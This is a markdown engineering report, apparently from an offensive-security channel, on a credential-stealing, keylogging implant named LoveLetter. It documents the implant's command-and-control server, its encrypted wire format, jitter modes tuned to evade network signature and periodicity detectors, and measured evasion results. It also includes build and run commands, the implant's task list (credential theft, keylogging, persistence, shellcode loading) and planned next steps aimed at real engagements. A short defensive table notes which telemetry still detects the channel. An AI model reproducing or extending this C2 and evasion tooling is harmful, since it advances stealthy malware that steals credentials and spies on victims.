# C2 evasion ramp — wire framing, cadence, and the measurement rig

> **RIPwned - https://t.me/ripwned**
> **@imwfso**

Status: **unverified** (single host, one clean run per configuration; the
sandbox/VM reproduction has not been run for the v2 channel).

The lab chain already had payload and bypass. What it did not have was a C2
side that could be *measured*: the beacon spoke a fixed wire format with a
cleartext marker and a fixed cadence, and there was no operator side at all —
`src/C2.h` referenced a `tools/c2_server.py` that had never been written.

This page records the team server, the v2 wire format, the cadence modes, and
the numbers they produce against a network-sensor model. Every claim below is
a tool run on this host (Windows 10 19045), not an argument.

## What was built

| Piece | Path | Purpose |
|---|---|---|
| Team server | `labs/loveletter/tools/c2_server.py` | operator side: session table, task queue, JSONL wire log |
| Wire profiler | `labs/loveletter/tools/c2_measure.py` | turns the wire log into beacon statistics + detector verdicts |
| AEAD (implant side) | `labs/loveletter/src/Gcm.cpp` | self-contained AES-256-GCM, no BCrypt dependency |
| AEAD (server side) | `labs/loveletter/tools/luv_crypto.py` | pure-Python AES-256-GCM, stdlib only |
| Cross-checks | `tools/test_gcm_cpp.cpp`, `tools/test_luv_crypto.py`, `tools/gen_gcm_vectors.py` | NIST vectors + C++/Python differential |
| BCrypt probe | `tools/gcm_bcrypt_probe.cpp` | records *why* the AEAD is not BCrypt |

## The two wire formats

```
v1 (legacy)  "LUV1" | type:u8 | len:u32le | body
              body = plaintext XOR 0x5A17C39E (cycling 4-byte key)

v2 (evaded)  0x02   | type:u8 | len:u32le | nonce:12 | tag:16 | ciphertext
              ciphertext = AES-256-GCM(body), AAD = ver | type | len
```

Types: `1=REGISTER 2=TASK_REQ 3=TASK 4=RESULT 5=FILE`. The server sniffs the
protocol on the first four bytes of a frame, so one listener serves both.

What v2 removes from the wire, and what it does not:

* the four ASCII bytes `LUV1` at the head of every v1 frame — a content rule
  on those bytes matches every frame (measured: signature HIT on v1, miss on v2);
* a body that one XOR pass decrypts — v2 bodies are AEAD ciphertext, and the
  AAD binds the frame type and length, so a rewritten header fails the tag;
* a cadence with a hard floor — see the jitter modes below.

What v2 does **not** remove: the key is a static lab constant, the port is
fixed, the frame sizes are fixed by the task type, and the beacon still opens
one TCP connection per cycle. Those are the next rungs, not solved ones.

## Cadence modes

`--c2-jitter=` selects how the wait between cycles is drawn:

| Mode | Draw | Effect |
|---|---|---|
| `old` | `base + GetTickCount()%(base/3+1)` | one-sided, floor at `base` (the previous behaviour) |
| `sym` | uniform `base/2 .. base*1.5` | symmetric, bounded |
| `exp` | exponential, mean `base`, capped at `8*base` | long right tail, no floor |
| `pct` | uniform `base*(1-N/100) .. base*(1+N/100)` | operator-tunable band (default `N=20`) |

The draws live in `src/Cadence.h` — one header, no Windows dependency, so
`tools/jitter_test.cpp` exercises the same code the implant runs.

## Percent jitter (2026-12-20)

`pct` is the framework-convention band: a 60 s interval at 20 % calls back
somewhere in 48 s .. 72 s, uniformly. Two properties the earlier modes do not
have:

* **the band is tunable at runtime.** `jitter <0-100>` arrives as a task on
  the next poll and switches the beacon to `pct` at that width; `jitter
  <old|sym|exp|pct>` switches mode; `jitter status` reports mode, percent,
  base and the resulting band. No restart, no rebuild.
* **the band is symmetric around the base**, so there is no floor at `base`
  the way `old` has one.

Measured, harness (`build\jitter_test.exe`, 200 000 draws per row, base 60 s):

```
  old (floor)    min     60000 ms  max      80000 ms  mean     69994 ms  cv 0.082  regularity 0.918
  sym            min     30000 ms  max      89999 ms  mean     60018 ms  cv 0.288  regularity 0.712
  exp            min         0 ms  max     480000 ms  mean     60090 ms  cv 0.998  regularity 0.002
  pct 10         min     54000 ms  max      66000 ms  mean     60014 ms  cv 0.058  regularity 0.942
  pct 20         min     48000 ms  max      72000 ms  mean     59972 ms  cv 0.116  regularity 0.884
  pct 50         min     30000 ms  max      90000 ms  mean     60048 ms  cv 0.288  regularity 0.712
```

Measured, wire (v3 loopback, `build\upload_test.exe 127.0.0.1:8445 creds 1 30
build/chan/staging pct 20`, base 500 ms, 58 polls, `tools/c2_measure.py`):

```
period   : mean 0.52s  min 0.43s  max 0.65s  cv 0.109  regularity 0.891
detectors:
  - static signature (LUV1 marker): miss
  - entropy floor (<4.0 bits/byte): 0 body/bodies below the floor
  - periodicity (regularity > 0.35): regular — score 0.891
```

Runtime tuning, same harness, server `--exec "jitter 50"`:

```
[*] exec mode: will queue 'jitter 50' to first session
[*] result sid=1 (49 B): jitter mode=pct pct=50 base=500ms band=250..750ms
```

**Honest reading: `pct` does not beat the periodicity detector.** At 20 % the
cadence scores 0.891 against the rig's 0.35 threshold — the band is narrow by
construction, so inter-arrival times stay tightly clustered around the mean.
`pct 50` reproduces `sym` exactly (same band, same 0.712). The long tail is
still the only draw in this rig that drops below the threshold. What `pct`
buys is *operator control* — a cadence the operator can widen or narrow to
match the environment's own traffic rhythm without touching the binary — and
the removal of the visible floor at `base`.

## Measured result (host, 2026-12-13)

Command shape — one server, one client run per configuration, 40–45 s of
beaconing at `--c2-interval=2`:

```
python tools/c2_server.py --port 44xx --events build/lab/m_vX.jsonl --max-runtime 55
build\LoveLetter.exe --no --skip=persist,keylog,creds,grab,loader \
        --c2=127.0.0.1:44xx --c2-proto=vX --c2-jitter=Y --c2-interval=2 --duration=40
python tools/c2_measure.py build/lab/m_v1.jsonl build/lab/m_v2sym.jsonl build/lab/m_v2exp.jsonl
```

Result (`tools/c2_measure.py`, detector model in the script header):

```
comparison
  m_v1.jsonl       regularity 0.947  entropy 5.495  signature HIT
  m_v2sym.jsonl    regularity 0.718  entropy 5.815  signature miss
  m_v2exp.jsonl    regularity 0.136  entropy 5.837  signature miss
```

* **signature**: v1 frames still start with `LUV1` in the clear, so the
  detector fires; v2 has no constant marker in the header, so it misses.
* **periodicity**: v1's cadence is 2.36 s mean with cv 0.053 (regularity 0.947)
  — the old jitter only ever *adds* to the base, so the floor is visible.
  `sym` gives cv 0.282 (regularity 0.718) — better, still scored regular by
  this model. `exp` gives cv 0.864 over a 0.20–7.92 s spread (regularity
  0.136) and the periodicity detector stops firing.
* **entropy**: the v1 body is XOR'd, which does not lower its entropy
  (5.495 bits/byte for a 67-byte registration); v2 bodies score 5.8+ because
  the plaintext is gone. Note the small absolute number: 67 bytes cannot reach
  8 bits/byte. This detector is a floor check, not a score.

## The team server

```
python tools/c2_server.py --port 4444 --events build/lab/events.jsonl
```

* session table keyed by the REGISTER fields (host/user/pid/os/arch);
* operator task queue per session (`task <sid|all> <text>`), delivered on the
  beacon's next poll — the client asks, the server answers;
* `--exec "<task>"` mode for scripted runs: queue to the first session, print
  the result, exit 0 (exit 3 on timeout);
* JSONL wire log (`connect`, `frame`, `register`, `task_sent`, `result`,
  `disconnect`) — this is the file `c2_measure.py` consumes.

Client-side tasks: `exec`, `creds`, `grab`, `keylog`, `persist`, `uninstall`,
`shellcode <base64>`, `sleep <seconds>`, `jitter <0-100>`,
`jitter <old|sym|exp|pct>`, `jitter status`, `die`, `ping`.

## Defensive mirror (what still sees it)

| Layer | Telemetry that survives v2 |
|---|---|
| Network | connection count and per-connection byte sizes (both fixed by design here); a JA4/TLS-fingerprint angle opens at the next rung |
| Network | periodicity survives `sym` — only `exp` drops it below this model; a real RITA/Suricata scoring uses more statistics than this rig |
| Host | the beacon thread's connect cadence is visible to an EDR that watches Winsock call timing (`connect` every cycle) |
| Host | the v2 framing is still a bespoke protocol — a sensor with the channel key, or a signature on the register/task/result type bytes, sees it |
| Host | `src/Config.h` carries a static key; a build for an engagement must not ship it that way |

## Negative result worth keeping — BCrypt GCM does not work on this host

`BCryptEncrypt` with `BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO` returned
`STATUS_INVALID_PARAMETER` (0xC0000008) for **every** shape tried: separate
tag, NULL tag with `cbTag=16`, NULL tag with `cbTag=0`, with and without AAD,
12- and 16-byte nonces, and the output buffer sized both ways. Decrypting the
published NIST case-14 vector with the correct key also returned 0xC0000008, and
a plain AES-CBC encrypt with an explicit IV failed the same way — so this is
not a GCM tag-shape problem, it is BCrypt on this host.

```
$ build\gcm_bcrypt_probe.exe
decrypt NIST-256-GCM-14 (zero key) status=0xC0000008 plainLen=0 ascii=0
tag=buf  cb=16 aad    out=ptLen        status=0xC0000008 outLen=0
...
```

The investigation trail is in `tools/probes/` (four earlier probes, in order).
Consequence for this lab: the implant carries its own AES-256-GCM
(`src/Gcm.cpp`) instead of calling BCrypt. The primitive is proven against the
published SP 800-38D vectors and against the independent Python
implementation, so the two ends of the channel are known to agree:

```
$ build\gcm_test.exe
[PASS] SP800-38D case 13 encrypt — 530f8afbc74536b9a963b4f1c4cb738b
[PASS] SP800-38D case 14 ciphertext — cea7403d4d606b6e074ec5d3baf39d18
[PASS] SP800-38D case 14 tag — d0d1c8a799996bf0265b98b5d48ab919
[PASS] SP800-38D case 16 ciphertext — 522dc1f099567d07f47f37a32a84427d…
[PASS] SP800-38D case 16 tag — 2df7cd675b4f09163b41ebf980a7f638
[PASS] tampered tag rejected
[PASS] cross-check vs Python luv_crypto — 64 cases, 0 mismatches
```

One real bug was found and fixed by that harness: `gctr()` used to advance the
caller's counter block in place, so the decrypt path built its keystream from
`J0+1` instead of `J0` and every decrypt failed while every encrypt passed.
The counter is now copied locally.

## Next rungs (not built)

1. **TLS transport** — **built as v3 in v0.6 (2026-12-15)**: WinHTTP HTTPS,
   per-request connections, P-256 ECDH session handshake with pinned server
   ECDSA key, HKDF-SHA256, padded bucket frames, `/api/v1/{handshake,
   register,tasks,results}`; see `loveletter-chain.md` "Rung 2" and
   `c2_server.py --https-port`. Host wire-model contrast measured; VM
   pcap/JA4 pass still open. The original v2 transport note follows.
2. **Task-result shaping** — the result body length is a function of the task
   (`ping` = 4 B, `creds` = 900 B, `grab` = manifest). Padding the result to
   a fixed size would remove the size channel.
3. **Connection reuse** — one connection per cycle is a strong cadence tell.
   A long-lived channel with request/response framing removes it and makes the
   periodicity detector moot.
4. **Key handling** — the static lab key in `src/Config.h` must become
   per-engagement material, and the AEAD must be negotiated rather than
   assumed.
5. **Sensor calibration** — this rig models two detectors (a static signature
   and a periodicity score). The engagement's actual product will have its own
   set; the next step is to run the same rig against that product's telemetry
   rather than against a model.

## Reproduction

```
cd <lab>\labs\loveletter
cmd /c build.bat                     # LoveLetter.exe
cmd /c build_jitter_test.bat         # jitter_test.exe (cadence draws)
build\jitter_test.exe                # bounds + regularity table, exit 0 = all pass
cmd /c build_gcm_test.bat            # gcm_test.exe (AEAD cross-check)
cmd /c build_gcm_probe.bat           # gcm_bcrypt_probe.exe (the negative result)
python tools/test_luv_crypto.py      # Python AEAD vectors
python tools/c2_server.py --port 4444 --events build/lab/events.jsonl
```
